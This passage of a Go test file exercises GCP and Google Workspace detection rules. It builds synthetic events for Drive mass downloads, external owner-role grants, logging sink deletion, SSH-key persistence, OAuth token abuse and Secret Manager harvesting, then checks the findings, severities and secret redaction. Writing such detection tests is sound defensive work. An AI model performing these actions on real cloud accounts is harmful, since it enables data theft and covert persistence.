			ID: fmt.Sprintf("drv-pos-dl20-%d", i), CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(time.Duration(i) * 20 * time.Second),
			NetworkSource: "203.0.113.71",
			Extra: map[string]string{
				"application_name": "drive", "event_name": "download",
				"customer_id": testGWSCustomerID, "actor_email": "exfil-distinct@example.com",
				"caller_ip": "203.0.113.71", "doc_id": fmt.Sprintf("doc-exfil-%02d", i),
				"doc_title": fmt.Sprintf("secret-file-%02d.xlsx", i),
			},
		})
	}

	// Positive 3: 25 downloads covering only 5 distinct doc_ids within 10 minutes.
	for i := 0; i < 25; i++ {
		events = append(events, model.Event{
			ID: fmt.Sprintf("drv-pos-dl25-%d", i), CaseID: "case-gws", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(time.Duration(i) * 15 * time.Second),
			NetworkSource: "203.0.113.72",
			Extra: map[string]string{
				"application_name": "drive", "event_name": "download",
				"customer_id": testGWSCustomerID, "actor_email": "exfil-vol@example.com",
				"caller_ip": "203.0.113.72", "doc_id": fmt.Sprintf("doc-repeat-%d", i%5),
				"doc_title": fmt.Sprintf("archive-%d.zip", i%5),
			},
		})
	}

	got := rule.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 Google Drive mass share/download findings, got %d: %+v", len(got), got)
	}
	shareFindings, dlFindings := 0, 0
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("expected high/high, got %s/%s", f.Severity, f.Confidence)
		}
		if !containsStr(f.Techniques, "T1530") {
			t.Errorf("expected T1530, got %v", f.Techniques)
		}
		if strings.Contains(f.Title, "mass share") {
			shareFindings++
		}
		if strings.Contains(f.Title, "mass download") {
			dlFindings++
		}
	}
	if shareFindings != 1 || dlFindings != 2 {
		t.Errorf("expected 1 share burst and 2 download bursts, got share=%d dl=%d", shareFindings, dlFindings)
	}
}

func TestCloudGCPGWS_ZeroTimestamps_InputsEquivalence_AndCatalogBands(t *testing.T) {
	ts := time.Date(2026, 7, 1, 18, 0, 0, 0, time.UTC)

	mixed := []model.Event{
		// 1. Undated SA key creation with secret to verify redaction.
		{
			ID: "inv-gcp-sakey", CaseID: "case-inv-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry,
			Extra: map[string]string{
				"service_name":    "iam.googleapis.com",
				"method_name":     "google.iam.admin.v1.CreateServiceAccountKey",
				"project_id":      testGCPProjectID,
				"resource_name":   "projects/proj-synthetic-001/serviceAccounts/svc@proj-synthetic-001.iam.gserviceaccount.com",
				"principal_email": "ops@example.com", "status_code": "0",
				"request_summary": `{"private_key":"NeverLeakGCPInvSecret1!"}`,
			},
		},
		// 2. Undated IAM privilege escalation.
		{
			ID: "inv-gcp-iam", CaseID: "case-inv-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry,
			Extra: map[string]string{
				"service_name": "cloudresourcemanager.googleapis.com",
				"method_name":  "SetIamPolicy", "project_id": testGCPProjectID,
				"resource_name":   "projects/proj-synthetic-001",
				"principal_email": "ops@example.com", "status_code": "0",
				"iam_roles_added": "roles/owner", "iam_members_added": "user:rogue@external.example.net",
			},
		},
		// 3. Undated logging tamper.
		{
			ID: "inv-gcp-log", CaseID: "case-inv-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry,
			Extra: map[string]string{
				"service_name": "logging.googleapis.com",
				"method_name":  "google.logging.v2.ConfigServiceV2.DeleteSink",
				"project_id":   testGCPProjectID, "resource_name": "projects/proj-synthetic-001/sinks/siem",
				"principal_email": "ops@example.com", "status_code": "0",
			},
		},
		// 4b. Undated GCS public exposure.
		{
			ID: "inv-gcp-gcs", CaseID: "case-inv-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry,
			Extra: map[string]string{
				"service_name": "storage.googleapis.com",
				"method_name":  "storage.buckets.setIamPolicy", "project_id": testGCPProjectID,
				"resource_name": "projects/_/buckets/pub-001", "principal_email": "ops@example.com",
				"status_code": "0", "iam_members_added": "allUsers",
			},
		},
		// 5. Undated GCE metadata SSH key persistence.
		{
			ID: "inv-gcp-gce", CaseID: "case-inv-gcp", Host: testGCPProjectID,
			EventType: eventGCPAuditEntry,
			Extra: map[string]string{
				"service_name": "compute.googleapis.com",
				"method_name":  "v1.compute.instances.setMetadata", "project_id": testGCPProjectID,
				"resource_name":   "projects/proj-synthetic-001/zones/us-central1-a/instances/vm-01",
				"principal_email": "ops@example.com", "status_code": "0",
				"metadata_keys": "ssh-keys",
			},
		},
		// 6. Undated GWS OAuth token abuse with token secret to verify redaction.
		{
			ID: "inv-gws-oauth", CaseID: "case-inv-gcp", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry,
			Extra: map[string]string{
				"application_name": "token", "event_name": "authorize",
				"customer_id": testGWSCustomerID, "actor_email": "victim@example.com",
				"app_name": "ThirdPartyMailer", "client_id": "12345.apps.googleusercontent.com",
				"oauth_scopes":   "https://mail.google.com/",
				"params_summary": "token=ya29.NeverLeakGCPInvSecret1!",
			},
		},
		// Unrelated noise event outside all GCP/GWS Inputs().
		{
			ID: "inv-gcp-noise", CaseID: "case-inv-gcp", Host: "wkstn01.example.com",
			EventType: model.EventProcessCreate, Timestamp: ts,
			ProcessName: "cmd.exe", CommandLine: "whoami",
		},
	}

	// 4a. Dated Secret Manager burst (5 calls across 2 synthetic projects) + 1 undated call.
	for i := 0; i < 5; i++ {
		proj := testGCPProjectID
		if i == 4 {
			proj = testGCPProjectID2
		}
		mixed = append(mixed, model.Event{
			ID: fmt.Sprintf("inv-gcp-sec-%d", i), CaseID: "case-inv-gcp", Host: proj,
			EventType: eventGCPAuditEntry, Timestamp: ts.Add(time.Duration(i) * 30 * time.Second),
			Extra: map[string]string{
				"service_name": "secretmanager.googleapis.com",
				"method_name":  "google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion",
				"project_id":   proj, "principal_email": "harvester@example.com",
				"secret_resource": fmt.Sprintf("projects/%s/secrets/s-%d/versions/latest", proj, i),
				"status_code":     "0",
			},
		})
	}
	mixed = append(mixed, model.Event{
		ID: "inv-gcp-sec-undated", CaseID: "case-inv-gcp", Host: testGCPProjectID,
		EventType: eventGCPAuditEntry,
		Extra: map[string]string{
			"method_name": "AccessSecretVersion", "project_id": testGCPProjectID,
			"principal_email": "harvester@example.com", "status_code": "0",
		},
	})

	// 7. Dated Drive external share burst (5 calls) + 1 undated call.
	for i := 0; i < 5; i++ {
		mixed = append(mixed, model.Event{
			ID: fmt.Sprintf("inv-gws-drv-%d", i), CaseID: "case-inv-gcp", Host: testGWSCustomerID,
			EventType: eventGWorkspaceEntry, Timestamp: ts.Add(time.Duration(i) * 30 * time.Second),
			Extra: map[string]string{
				"application_name": "drive", "event_name": "change_document_visibility",
				"customer_id": testGWSCustomerID, "actor_email": "bulk@example.com",
				"doc_id": fmt.Sprintf("doc-inv-%d", i), "doc_title": fmt.Sprintf("doc-%d.pdf", i),
				"visibility": "public",
			},
		})
	}
	mixed = append(mixed, model.Event{
		ID: "inv-gws-drv-undated", CaseID: "case-inv-gcp", Host: testGWSCustomerID,
		EventType: eventGWorkspaceEntry,
		Extra: map[string]string{
			"application_name": "drive", "event_name": "change_document_visibility",
			"customer_id": testGWSCustomerID, "actor_email": "bulk@example.com",
			"doc_id": "doc-inv-undated", "visibility": "public",
		},
	})

	sevRank := map[string]int{
		model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4,
	}
	confRank := map[string]int{
		model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3,
	}

	src := model.SliceSource(mixed)
	rules := cloudGCPGWSRules()
	if len(rules) != 7 {
		t.Fatalf("expected 7 cloud GCP/GWS rules, got %d", len(rules))
	}

	for _, r := range rules {
		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("missing catalog entry for %s", r.ID())
		}

		fullFindings := r.Evaluate(mixed)
		if len(fullFindings) == 0 {
			t.Errorf("expected rule %s to fire on mixed GCP/GWS corpus", r.ID())
		}

		in, ok := r.(interface{ Inputs() model.EventFilter })
		if !ok {
			t.Fatalf("rule %s must implement Inputs()", r.ID())
		}
		filtered, err := src.Load(in.Inputs())
		if err != nil {
			t.Fatal(err)
		}
		typedFindings := r.Evaluate(filtered)
		if mustJSON(t, withoutCreatedAt(fullFindings)) != mustJSON(t, withoutCreatedAt(typedFindings)) {
			t.Errorf("rule %s: findings differ between full event set and Inputs() filter", r.ID())
		}

		for _, f := range fullFindings {
			if strings.Contains(f.Title+" "+f.Description, "0001-01-01") {
				t.Errorf("rule %s printed zero year 0001: %s", r.ID(), f.Description)
			}
			if strings.Contains(f.Title+" "+f.Description, "NeverLeakGCPInvSecret1!") {
				t.Errorf("rule %s leaked unredacted secret: %s", r.ID(), f.Description)
			}
			if !f.FirstSeen.IsZero() && f.FirstSeen.Year() < 1900 {
				t.Errorf("rule %s produced invalid FirstSeen year %d", r.ID(), f.FirstSeen.Year())
			}
			if sevRank[f.Severity] < sevRank[doc.BaseSeverity] || sevRank[f.Severity] > sevRank[doc.MaxSeverity] {
				t.Errorf("rule %s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("rule %s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
		}
	}
}
